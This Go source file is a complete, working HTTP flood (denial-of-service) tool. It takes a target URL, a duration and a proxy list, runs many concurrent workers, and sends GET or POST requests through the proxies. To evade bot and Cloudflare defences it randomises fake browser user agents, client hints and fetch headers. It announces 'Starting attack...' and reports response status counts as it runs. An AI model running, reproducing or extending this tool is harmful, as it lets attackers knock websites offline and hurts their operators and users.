package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
)

type UA struct {
	UserAgent          string
	SecChUa            string
	SecChUaPlatform    string
	SecChUaMobile      string
	FullVersionList    string
	Major              int
	Version            string 
}

func init() {

	rand.Seed(time.Now().UnixNano())
}

func randomInt(min, max int) int {
	return rand.Intn(max-min+1) + min
}


func GenerateRandomUA_rootkawun() UA {
	majors := []int{126, 127, 128, 129, 130, 131, 135, 136, 137, 138, 139, 140}
	templates := map[int]struct {
		secTemplate  string
		fullTemplate string
	}{
		126: {`"Not/A)Brand";v="8", "Chromium";v="126", "Google Chrome";v="126"`,
			`"Not/A)Brand";v="99.0.0.0", "Google Chrome";v="126.0.%d.%d", "Chromium";v="126.0.%d.%d"`},
		127: {`"Not)A;Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"`,
			`"Not)A;Brand";v="99.0.0.0", "Google Chrome";v="127.0.%d.%d", "Chromium";v="127.0.%d.%d"`},
		128: {`"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"`,
			`"Chromium";v="128.0.%d.%d", "Not;A=Brand";v="24.0.0.0", "Google Chrome";v="128.0.%d.%d"`},
		129: {`"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"`,
			`"Google Chrome";v="129.0.%d.%d", "Not=A?Brand";v="8.0.0.0", "Chromium";v="129.0.%d.%d"`},
		130: {`"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"`,
			`"Chromium";v="130.0.%d.%d", "Google Chrome";v="130.0.%d.%d", "Not?A_Brand";v="99.0.0.0"`},
		131: {`"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"`,
			`"Google Chrome";v="131.0.%d.%d", "Chromium";v="131.0.%d.%d", "Not_A Brand";v="24.0.0.0"`},
		135: {`"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"`,
			`"Google Chrome";v="135.0.%d.%d", "Not-A.Brand";v="8.0.0.0", "Chromium";v="135.0.%d.%d"`},
		136: {`"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"`,
			`"Chromium";v="136.0.%d.%d", "Google Chrome";v="136.0.%d.%d", "Not.A/Brand";v="99.0.0.0"`},
		137: {`"Google Chrome";v="137", "Chromium";v="137", "Not/A)Brand";v="24"`,
			`"Google Chrome";v="137.0.%d.%d", "Chromium";v="137.0.%d.%d", "Not/A)Brand";v="24.0.0.0"`},
		138: {`"Not)A;Brand";v="8", "Chromium";v="138", "Google Chrome";v="138"`,
			`"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.%d.%d", "Google Chrome";v="138.0.%d.%d"`},
		139: {`"Not;A=Brand";v="99", "Google Chrome";v="139", "Chromium";v="139"`,
			`"Not;A=Brand";v="99.0.0.0", "Google Chrome";v="139.0.%d.%d", "Chromium";v="139.0.%d.%d"`},
		140: {`"Chromium";v="140", "Not=A?Brand";v="24", "Google Chrome";v="140"`,
			`"Chromium";v="140.0.%d.%d", "Not=A?Brand";v="24.0.0.0", "Google Chrome";v="140.0.%d.%d"`},
	}

	oses := []struct {
		Name     string
		Platform string
		Mobile   string
	}{
		{"Windows NT 10.0; Win64; x64", "Windows", "?0"},
		{"X11; Linux x86_64", "Linux", "?0"},
		{"Macintosh; Intel Mac OS X 10_15_7", "macOS", "?0"},
		{"Linux; Android 14; Pixel 7", "Android", "?1"},
		{"Linux; Android 13; Samsung Galaxy S23", "Android", "?1"},
		{"iPhone; CPU iPhone OS 17_0 like Mac OS X", "iOS", "?1"},
	}


	major := majors[rand.Intn(len(majors))]
	rnd := randomInt(4000, 7000)
	last := randomInt(20, 100)
	version := fmt.Sprintf("%d.0.%d.%d", major, rnd, last)

	tpl := templates[major]
	secChUa := tpl.secTemplate
	fullVersionList := fmt.Sprintf(tpl.fullTemplate, rnd, last, rnd, last)

	os := oses[rand.Intn(len(oses))]

	var userAgent string
	r := rand.Float64()

	if os.Platform == "Android" {
		userAgent = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Mobile Safari/537.36", os.Name, major)
	} else if os.Platform == "iOS" {
		userAgent = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/%d.0.0.0 Mobile/15E148 Safari/604.1", os.Name, major)
	} else {

		if r < 0.96 {
			userAgent = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36", os.Name, major)

		} else if r < 0.97 {

			os = struct {
				Name     string
				Platform string
				Mobile   string
			}{"Windows NT 10.0; Win64; x64", "Windows", "?0"}
			userAgent = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36 Edg/%d.0.0.0", os.Name, major, major)
			secChUa = strings.ReplaceAll(secChUa, "Google Chrome", "Microsoft Edge")
			fullVersionList = strings.ReplaceAll(fullVersionList, "Google Chrome", "Microsoft Edge")
		} else if r < 0.99 {

			os = struct {
				Name     string
				Platform string
				Mobile   string
			}{"Windows NT 10.0; Win64; x64", "Windows", "?0"}
			userAgent = fmt.Sprintf("Mozilla/5.0 (%s) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36", os.Name, major)
			secChUa = strings.ReplaceAll(secChUa, "Google Chrome", "Brave")
			fullVersionList = strings.ReplaceAll(fullVersionList, "Google Chrome", "Brave")
		} else {

			os = struct {
				Name     string
				Platform string
				Mobile   string
			}{"Windows NT 10.0; Win64; x64", "Windows", "?0"}
			userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 OPR/122.0.0.0"
			secChUa = `"Not)A;Brand";v="8", "Chromium";v="138", "Opera";v="122"`
			fullVersionList = `"Not)A;Brand";v="8.0.0.0", "Chromium";v="138.0.7204.251", "Opera";v="122.0.5643.17"`
		}
	}

	return UA{
		UserAgent:       userAgent,
		SecChUa:         secChUa,
		SecChUaPlatform: fmt.Sprintf(`"%s"`, os.Platform),
		SecChUaMobile:   os.Mobile,
		FullVersionList: fullVersionList,
		Major:           major,
		Version:         version,
	}
}



const (
	ColorRed    = "\033[31m"
	ColorGreen  = "\033[32m"
	ColorYellow = "\033[33m"
	ColorBlue   = "\033[34m"
	ColorPurple = "\033[35m"
	ColorCyan   = "\033[36m"
	ColorWhite  = "\033[37m"
	ColorReset  = "\033[0m"
	ColorBold   = "\033[1m"
)

var userAgents = []string{
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36 OPR/122.0.0.0",
	"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Mobile Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
  "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:143.0) Gecko/20100101 Firefox/143.0",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
}

func randomUA() string {
	return userAgents[rand.Intn(len(userAgents))]
}

func loadProxies(filename string) []string {
	file, err := os.Open(filename)
	if err != nil {
		fmt.Printf("%s[FATAL]%s Cannot open proxy file: %v\n", ColorRed, ColorReset, err)
		os.Exit(1)
	}
	defer file.Close()

	var proxies []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		proxies = append(proxies, strings.TrimSpace(scanner.Text()))
	}

	fmt.Printf("%s[%sGO/KAWUN%s] Loaded Proxies: (%s%d%s)\n", 
					ColorBold+ColorWhite, ColorBold+ColorBlue, ColorBold+ColorWhite,ColorBold+ColorBlue,len(proxies),ColorBold+ColorWhite)
	return proxies
}

func buildClient(proxyAddr string) *http.Client {
	proxyURL, err := url.Parse("http://" + proxyAddr)
	if err != nil {
		return nil
	}

	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
			MinVersion:         tls.VersionTLS12,
			CurvePreferences: []tls.CurveID{
				tls.X25519, tls.CurveP256,
			},
			CipherSuites: []uint16{
				tls.TLS_AES_128_GCM_SHA256,
				tls.TLS_AES_256_GCM_SHA384,
				tls.TLS_CHACHA20_POLY1305_SHA256,
				tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
				tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
				tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
				tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
				tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305,
				tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305,
			},
		},
		Proxy: http.ProxyURL(proxyURL),
		DialContext: (&net.Dialer{
			Timeout:   10 * time.Second,
			KeepAlive: 60 * time.Second,
			DualStack: true,
		}).DialContext,
		ForceAttemptHTTP2:     true,
		MaxIdleConns:          10000,
		MaxIdleConnsPerHost:   1000,
		MaxConnsPerHost:       1000,
		IdleConnTimeout:       90 * time.Second,
		TLSHandshakeTimeout:   10 * time.Second,
		ExpectContinueTimeout: 3 * time.Second,
		ResponseHeaderTimeout: 30 * time.Second,
	}

	http2.ConfigureTransport(transport)

	return &http.Client{
		Transport: transport,
		Timeout:   120 * time.Second,
	}
}

func generateAcceptLanguage() string {
	langs := []string{
		"en-US,en;q=0.9",
		"en-GB,en;q=0.9",
		"en-CA,en;q=0.9",
		"en-AU,en;q=0.9",
		"en-IN,en;q=0.9",
		"en-ZA,en;q=0.9",
		"en-US,en;q=0.8,fr;q=0.6",
		"en-GB,en;q=0.8,de;q=0.6",
		"en-US,en;q=0.8,es;q=0.6",
		"en-US,en;q=0.8,tr;q=0.6",
		"en-US,en;q=0.8,ru;q=0.6",
		"en-US,en;q=0.8,ar;q=0.6",
		"en-US,en;q=0.8,ja;q=0.6",
		"en-US,en;q=0.8,zh-CN;q=0.6",
		"en-US,en;q=0.8,pt;q=0.6",
		"en-US,en;q=0.8,it;q=0.6",
		"en-US,en;q=0.8,nl;q=0.6",
		"en-US,en;q=0.8,pl;q=0.6",
		"en-US,en;q=0.8,sv;q=0.6",

		"tr-TR,tr;q=0.9,en;q=0.8",
		"tr,en-US;q=0.8,en;q=0.6",
		"tr-TR,en-US;q=0.8,en;q=0.7",
		"tr-TR,tr;q=0.8,de;q=0.6",

		"de-DE,de;q=0.9,en;q=0.8",
		"de-AT,de;q=0.9,en;q=0.8",
		"de-CH,de;q=0.9,en;q=0.8",
		"de-DE,en;q=0.8,fr;q=0.6",

		"fr-FR,fr;q=0.9,en;q=0.8",
		"fr-CA,fr;q=0.9,en;q=0.8",
		"fr-BE,fr;q=0.9,en;q=0.8",

		"es-ES,es;q=0.9,en;q=0.8",
		"es-MX,es;q=0.9,en;q=0.8",
		"es-AR,es;q=0.9,en;q=0.8",

		"ru-RU,ru;q=0.9,en;q=0.8",
		"ru-UA,ru;q=0.9,en;q=0.8",

		"ja-JP,ja;q=0.9,en;q=0.8",
		"zh-CN,zh;q=0.9,en;q=0.8",
		"zh-TW,zh;q=0.9,en;q=0.8",
		"zh-HK,zh;q=0.9,en;q=0.8",

		"ar-SA,ar;q=0.9,en;q=0.8",
		"ar-EG,ar;q=0.9,en;q=0.8",

		"pt-BR,pt;q=0.9,en;q=0.8",
		"pt-PT,pt;q=0.9,en;q=0.8",

		"it-IT,it;q=0.9,en;q=0.8",
		"nl-NL,nl;q=0.9,en;q=0.8",
		"pl-PL,pl;q=0.9,en;q=0.8",
		"sv-SE,sv;q=0.9,en;q=0.8",
	}

	return langs[rand.Intn(len(langs))]
}


func generateAcceptEncoding() string {
	encodings := []string{
		"gzip, deflate, br",
		"gzip, deflate",
		"gzip, br",
		"deflate, gzip",
	}
	return encodings[rand.Intn(len(encodings))]
}

func generateSecHeaders() (string, string, string) {
	secFetchModes := []string{"navigate", "cors", "no-cors", "same-origin"}
	secFetchSites := []string{"none", "same-origin", "same-site", "cross-site"}
	secFetchDests := []string{"document", "empty", "frame", "iframe", "image", "object", "script", "style", "worker"}

	return secFetchModes[rand.Intn(len(secFetchModes))],
		secFetchSites[rand.Intn(len(secFetchSites))],
		secFetchDests[rand.Intn(len(secFetchDests))]
}

func getStatusCodeColor(statusCode int) string {
	switch {
	case statusCode >= 200 && statusCode < 300:
		return ColorGreen
	case statusCode >= 300 && statusCode < 400:
		return ColorBlue
	case statusCode >= 400 && statusCode < 500:
		return ColorRed
	case statusCode >= 500:
		return ColorPurple
	default:
		return ColorWhite
	}
}

func getCacheStatusColor(cacheStatus string) string {
	switch cacheStatus {
	case "HIT", "HITT":
		return ColorGreen
	case "MISS":
		return ColorYellow
	case "DYNAMIC":
		return ColorBlue
	case "EXPIRED", "BYPASS":
		return ColorPurple
	case "NONE":
		return ColorRed
	default:
		return ColorWhite
	}
}

func checkCloudflare(target string) bool {
	client := &http.Client{
		Timeout: 10 * time.Second,
	}
	
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return false
	}
	
	req.Header.Set("User-Agent", randomUA())
	
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	
	serverHeader := resp.Header.Get("Server")
	cfRay := resp.Header.Get("CF-RAY")
	
	return serverHeader == "cloudflare" || cfRay != ""
}

func sendRequest(client *http.Client, target string, isCloudflare bool, method string, ualar UA) (int, string, error) {

	var req *http.Request
	var err error

	if method == "POST" {
		req, err = http.NewRequest("POST", target, strings.NewReader("data=attack"))
		if err != nil {
			return 0, "", err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	} else {
		req, err = http.NewRequest("GET", target, nil)
		if err != nil {
			return 0, "", err
		}
	}
	
	req.Header.Set("User-Agent", ualar.UserAgent)
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7")
	req.Header.Set("Accept-Language", generateAcceptLanguage())
	req.Header.Set("Accept-Encoding", "gzip, deflate, br, zstd")
	req.Header.Set("Connection", "keep-alive")
	req.Header.Set("Upgrade-Insecure-Requests", "1")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
  	req.Header.Set("Referer", target)
	
	secFetchMode, secFetchSite, secFetchDest := generateSecHeaders()
	req.Header.Set("Sec-Fetch-Mode", secFetchMode)
	req.Header.Set("Sec-Fetch-Site", secFetchSite)
	req.Header.Set("Sec-Fetch-Dest", secFetchDest)
	req.Header.Set("Sec-Fetch-User", "?1")
	req.Header.Set("Sec-Ch-Ua", ualar.SecChUa)
	req.Header.Set("Sec-Ch-Ua-Mobile", ualar.SecChUaMobile)
	req.Header.Set("Sec-Ch-Ua-Platform", ualar.SecChUaPlatform)
	req.Header.Set("Sec-Ch-Ua-Full-Version-List", ualar.FullVersionList)
	req.Header.Set("DNT", "1")
	req.Header.Set("TE", "trailers")

	resp, err := client.Do(req)
	if err != nil {
		return 0, "", err
	}
	
	var cacheStatus string
	if isCloudflare {
		cacheStatus = resp.Header.Get("cf-cache-status")
		if cacheStatus == "" {
			cacheStatus = "NONE"
		}
	} else {
		cacheStatus = ""
	}
	
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode, cacheStatus, nil
}

func clearLines(lines int) {
	for i := 0; i < lines; i++ {
		fmt.Printf("\033[1A\033[2K")
	}
}

func flood(target string, proxies []string, duration int, method string) {
	var totalSent int64
	var statusCounts sync.Map
	var cacheStatusCounts sync.Map
	var lock sync.Mutex
	var lastTotal int64
	var lastTime time.Time
	var maxRPS float64
	var totalRPS float64
	var rpsCount int
	
	startTime := time.Now()
	end := startTime.Add(time.Duration(duration) * time.Second)

	isCloudflare := checkCloudflare(target)
	
	//fmt.Printf("%s%s | %s%s | Proxies: %s%d%s",ColorBold+ColorWhite,target,ColorBlue+ColorWhite,method,ColorBold+ColorBlue,len(proxies),ColorBold+ColorWhite)
	if isCloudflare {
		fmt.Printf("%s[%sGO/KAWUN%s] Cloudflare: (%sDetected%s)\n", 
					ColorBold+ColorWhite, ColorBold+ColorBlue, ColorBold+ColorWhite,ColorBold+ColorBlue,ColorBold+ColorWhite)

	} else {
				fmt.Printf("%s[%sGO/KAWUN%s] Cloudflare: (%sNot Detected%s)\n", 
					ColorBold+ColorWhite, ColorBold+ColorBlue, ColorBold+ColorWhite,ColorBold+ColorYellow,ColorBold+ColorWhite)
	}
	fmt.Printf("%s[%sGO/KAWUN%s] Starting attack...\n", 
					ColorBold+ColorWhite, ColorBold+ColorBlue, ColorBold+ColorWhite)

	var wg sync.WaitGroup
	concurrentWorkers := len(proxies) * 3
	
	for i := 0; i < concurrentWorkers; i++ {
		proxy := proxies[i%len(proxies)]
		wg.Add(1)
		go func(proxy string, workerID int) {
			defer wg.Done()
			client := buildClient(proxy)
			if client == nil {
				return
			}
			
			for time.Now().Before(end) {
				bok := GenerateRandomUA_rootkawun()
				statusCode, cacheStatus, err := sendRequest(client, target, isCloudflare, method,bok)
				if err == nil {
					atomic.AddInt64(&totalSent, 1)
					
					lock.Lock()
					count, _ := statusCounts.LoadOrStore(statusCode, 0)
					statusCounts.Store(statusCode, count.(int)+1)
					if cacheStatus != "" {
						cacheCount, _ := cacheStatusCounts.LoadOrStore(cacheStatus, 0)
						cacheStatusCounts.Store(cacheStatus, cacheCount.(int)+1)
					}
					lock.Unlock()
				}
				
				if workerID%2 == 0 {
					time.Sleep(time.Millisecond * 5)
				} else {
					time.Sleep(time.Millisecond * 8)
				}
			}
		}(proxy, i)
	}

	statsTicker := time.NewTicker(1000 * time.Millisecond)
	defer statsTicker.Stop()

	lastTime = time.Now()
	
	statsRunning := true
	go func() {
		for statsRunning {
			select {
			case <-statsTicker.C:
				if time.Now().After(end) {
					statsRunning = false
					return
				}
				
				currentTotal := atomic.LoadInt64(&totalSent)
				elapsed := time.Since(startTime)
				progress := (elapsed.Seconds() / float64(duration)) * 100
				if progress > 100 {
					progress = 100
				}
				
				now := time.Now()
				reqPerSecond := float64(currentTotal-lastTotal) / now.Sub(lastTime).Seconds()
				
				if reqPerSecond > maxRPS {
					maxRPS = reqPerSecond
				}
				totalRPS += reqPerSecond
				rpsCount++
				
				lastTotal = currentTotal
				lastTime = now
				
				//clearLines(5)
				

				fmt.Printf("%s[%sGO/KAWUN%s] Status: (", 
					ColorBold+ColorWhite, ColorBold+ColorBlue, ColorBold+ColorWhite)

				first := true
				statusCounts.Range(func(key, value interface{}) bool {
					statusCode := key.(int)
					count := value.(int) 
					color := getStatusCodeColor(statusCode)
					if !first {
						fmt.Printf(",")
					}
					fmt.Printf("%s%d%s:%s%d%s", color, statusCode, ColorReset, ColorBold+ColorWhite, count, ColorReset)
					first = false
					return true
				})
				fmt.Printf("%s)\n",ColorBold+ColorWhite)


				statusCounts = sync.Map{}


				
			}
		}
	}()

	wg.Wait()
	statsRunning = false
	time.Sleep(300 * time.Millisecond)
	

	
	

}

func main() {
	if len(os.Args) < 4 {
		fmt.Printf("%sUsage:%s go run kawun.go <url> <duration> <proxy.txt> [GET/POST]\n", ColorBold+ColorRed, ColorReset)
		fmt.Printf("%sDefault method:%s GET\n", ColorBold+ColorYellow, ColorReset)
		return
	}
	
	rand.Seed(time.Now().UnixNano())

	target := os.Args[1]
	duration := 0
	fmt.Sscanf(os.Args[2], "%d", &duration)
	proxies := loadProxies(os.Args[3])
	
	method := "GET"
	if len(os.Args) > 4 {
		method = strings.ToUpper(os.Args[4])
		if method != "GET" && method != "POST" {
			fmt.Printf("%sInvalid method:%s %s, using GET\n", ColorRed, ColorReset, method)
			method = "GET"
		}
	}
	
	flood(target, proxies, duration, method)
	
}